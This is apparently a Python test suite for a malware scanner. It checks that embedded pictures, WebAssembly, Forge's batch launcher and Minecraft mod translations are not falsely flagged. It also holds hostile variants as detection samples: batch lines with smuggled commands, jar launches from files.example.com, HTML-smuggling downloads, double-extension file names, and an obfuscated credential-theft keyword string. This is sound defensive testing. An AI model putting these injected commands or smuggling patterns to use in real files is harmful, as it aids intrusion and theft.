# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""False alarms found by rating 18,182 files of an ordinary PC: pictures and WebAssembly in scripts, Iterator.zip.js in an npm package,
the batch file in Forge's installer, translations in a Java archive. Each with the harmful file that looks like it. All samples are made
here and only read."""
import base64
import io
import os
import random
import unittest
import zipfile
import zlib

from tests import _env  # noqa: F401
import embedded as M
import engine as E

BLOCK, SMUGGLED, DOUBLE, CARRIES = 'large hidden base64 block', 'HTML smuggling', 'double extension', 'carries a Windows program'
P = lambda x: x.replace('~~', '')  # noqa: E731
CLASS = b'\xca\xfe\xba\xbe' + bytes(40)
b64 = lambda b: base64.b64encode(b).decode()  # noqa: E731


def chunk(kind, b):
    return len(b).to_bytes(4, 'big') + kind + b + zlib.crc32(kind + b).to_bytes(4, 'big')


def png(wide=120, high=60, more=b'', behind=b'', extra=b'', rows=None):
    """A real picture. more: hidden behind the dots, behind: after the end, extra: a remark."""
    r = random.Random(5)
    dots = b''.join(b'\0' + bytes(r.choices(range(100, 108), k=wide * 3)) for _ in range(high)) if rows is None else rows
    return (b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', wide.to_bytes(4, 'big') + high.to_bytes(4, 'big') + b'\x08\x02\0\0\0')
            + (chunk(b'tEXt', extra) if extra else b'') + chunk(b'IDAT', zlib.compress(dots) + more) + chunk(b'IEND', b'') + behind)


def noisy(rows):
    return b''.join(b'\0' + os.urandom(360) for _ in range(rows))


def leb(n):
    out = b''
    while n > 127:
        out, n = out + bytes([n & 127 | 128]), n >> 7
    return out + bytes([n])


def wasm(size=9000, behind=b'', notes=0):
    r = random.Random(6)
    return b'\0asm\1\0\0\0' + b'\1' + leb(4) + b'\1\x60\0\0' + (b'\0' + leb(notes) + bytes(notes) if notes else b'') + b'\x0a' + leb(size) + bytes(r.choices(range(32, 64), k=size)) + behind


def rate(name, data):
    r = E.new_result(name)
    r['name'] = name.rsplit('/', 1)[-1]
    E.analyze_blob(r, name, data if isinstance(data, bytes) else data.encode(), E.new_ctx(), 0)
    return E.finalize(r)


def says(r, what):
    return any(what in x[1] for x in r['reasons'])


def archive(**files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, 'w') as z:
        for name, data in files.items():
            z.writestr(name, data)
    return b.getvalue()


class WholePictures(unittest.TestCase):
    def test_a_picture_is_a_picture(self):
        self.assertTrue(M.picture(png()))
        self.assertTrue(M.picture(png(extra=b'Software\0a painter')))
        self.assertTrue(M.module(wasm()))
        self.assertTrue(M.module(wasm(notes=300)))

    def test_anything_more_is_not(self):
        hidden = os.urandom(5000)
        for name, b in {'behind the end': png(behind=hidden), 'one byte behind': png(behind=b'x'), 'behind the dots': png(more=hidden), 'as a remark': png(extra=b'a\0' + b'x' * 20000),
                        'too many dots': png(high=60, rows=bytes(361 * 61)), 'too few dots': png(high=60, rows=bytes(361 * 59)), 'cut off': png()[:-20], 'only the start': png()[:8] + hidden,
                        'noise as dots': png(rows=noisy(60)), 'noise in some rows': png(rows=noisy(12) + bytes(361 * 48)),
                        'nothing': b'', 'only a head': png()[:33]}.items():
            with self.subTest(name):
                self.assertFalse(M.picture(b))
        for name, b in {'behind the end': wasm(behind=hidden), 'cut off': wasm()[:-1], 'as a remark': wasm(notes=20000), 'noise': b'\0asm\1\0\0\0\x0b' + leb(9000) + os.urandom(9000), 'only the start': b'\0asm\1\0\0\0' + b'\xff' * 5000}.items():
            with self.subTest(name):
                self.assertFalse(M.module(b))

    def test_woven_pictures(self):
        """Pictures that appear step by step have their dots in seven rounds."""
        dots = 0
        for x, y, dx, dy in ((0, 0, 8, 8), (4, 0, 8, 8), (0, 4, 4, 8), (2, 0, 4, 4), (0, 2, 2, 4), (1, 0, 2, 2), (0, 1, 1, 2)):
            w, h = len(range(x, 33, dx)), len(range(y, 21, dy))
            dots += h * (1 + 3 * w) if w else 0
        b = b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', (33).to_bytes(4, 'big') + (21).to_bytes(4, 'big') + b'\x08\x02\0\0\1') + chunk(b'IDAT', zlib.compress(bytes(dots))) + chunk(b'IEND', b'')
        self.assertTrue(M.picture(b))

    def test_a_picture_that_would_fill_the_memory(self):
        self.assertFalse(M.picture(png(wide=60000, high=60000, rows=bytes(1000))))


class InScripts(unittest.TestCase):
    def test_scripts_with_pictures(self):
        for name, text in {'extension.js': f'const icon = "data:image/png;base64,{b64(png())}";\nshow(icon);\n', 'yoga.js': f'export const wasm = "{b64(wasm())}";\nload(wasm);\n',
                           'window.ps1': f'$icon = "{b64(png())}"\nShow-Window $icon\n', 'window.py': f'ICON = "{b64(png())}"\nshow(ICON)\n'}.items():
            with self.subTest(name):
                self.assertFalse(says(rate(name, text), BLOCK))

    def test_what_only_looks_like_one(self):
        hidden = os.urandom(6000)
        for how, b in {'behind a picture': png(behind=hidden), 'inside its dots': png(more=hidden), 'as its dots': png(rows=noisy(60)), 'only its start': png()[:16] + hidden, 'no picture': hidden, 'behind a module': wasm(behind=hidden)}.items():
            with self.subTest(how):
                self.assertTrue(says(rate('a.js', f'const x = "data:image/png;base64,{b64(b)}";\nshow(x);\n'), BLOCK))
        for reads in ('$b.GetPixel(1, 1)', '$b.LockBits($r, 1, 2)'):
            with self.subTest(reads):
                self.assertTrue(says(rate('a.ps1', f'$x = "{b64(png())}"\n{reads}\n'), BLOCK))

    def test_pages_that_save_something(self):
        page = '<!doctype html><html><body><script>const x = "%s"; const a = document.createElement("a"); a.download = "report.txt"; a.href = URL.createObjectURL(make(y));</script></body></html>'
        self.assertFalse(says(rate('report.html', page % b64(png(400, 300))), SMUGGLED))
        for how, b in {'behind a picture': png(400, 300, behind=os.urandom(9000)), 'as its dots': png(300, 60, rows=b''.join(b'\0' + os.urandom(900) for _ in range(60))), 'no picture': os.urandom(60000), 'a module': wasm(60000)}.items():
            with self.subTest(how):
                self.assertTrue(says(rate('report.html', page % b64(b)), SMUGGLED))


class InArchives(unittest.TestCase):
    def test_names_in_npm_packages(self):
        code = 'module.exports = 1;\n'
        self.assertEqual(rate('a.zip', archive(**{'node_modules/es-iterator-helpers/test/Iterator.zip.js': code}))['level'], 'low')
        for name in ('invoice.pdf.js', 'docs/invoice.pdf.js', 'node_modules.pdf.js', 'node_modules/a/invoice.pdf.exe', 'node_modules/a/invoice.pdf.vbs', 'my_node_modules/a/invoice.pdf.js'):
            with self.subTest(name):
                self.assertTrue(says(rate('a.zip', archive(**{name: code})), DOUBLE))

    def test_the_batch_file_of_forge(self):
        bat = ('@echo off\r\nREM Forge requires a configured set of both JVM and program arguments.\r\nREM Add {such as nogui} before the %* or\r\nREM  pass them to this script directly\r\n'
               'java @user_jvm_args.txt @libraries/net/minecraftforge/forge/1.20.1-47.4.0/win_args.txt %*\r\npause\r\n')
        r = rate('forge-installer.jar', archive(**{'data/run.bat': bat, 'a/Main.class': CLASS}))
        self.assertEqual((r['level'], says(r, CARRIES)), ('low', False), r['reasons'])
        for how, x in {'a second command': bat.replace(' %*', ' %* & calc.exe'), 'one more line': bat + 'start calc.exe\r\n', 'behind a remark': bat.replace('directly', 'directly & calc.exe'),
                       'a share': bat.replace('@libraries', '-jar //files.example.com/a.jar @libraries'), 'an address': bat.replace('@libraries', '-Dx=http://files.example.com/a @libraries'),
                       'into a file': bat.replace(' %*', ' %* > a.bat'), 'another program': bat.replace('java @user', 'jav @user'), 'not plain letters': bat + '\u00e4\r\n', 'very long': bat + 'REM a\r\n' * 3000}.items():
            with self.subTest(how):
                self.assertTrue(says(rate('forge-installer.jar', archive(**{'data/run.bat': x, 'a/Main.class': CLASS})), CARRIES))
        for other in ('run.vbs', 'run.ps1', 'run.exe'):
            with self.subTest(other):
                self.assertTrue(says(rate('a.jar', archive(**{'data/run.bat': bat, other: 'x', 'a/Main.class': CLASS})), CARRIES))

    def test_translations(self):
        text = P('{"a": "Your Lunar~~Client and .fea~~ther accounts, local sto~~rage and login da~~ta"}')
        self.assertEqual(rate('l10n.jar', archive(**{'lang/en.json': text, 'META-INF/MANIFEST.MF': 'a: b\n'}))['score'], 0)
        for code in ('a/Main.class', 'a/Main.class/', 'META-INF/jars/lib.jar'):
            with self.subTest(code):
                self.assertTrue(says(rate('mod.jar', archive(**{'lang/en.json': text, code: b'\xca\xfe\xba\xbe' + bytes(40)})), 'mod reads Minecraft'))


if __name__ == '__main__':
    unittest.main()
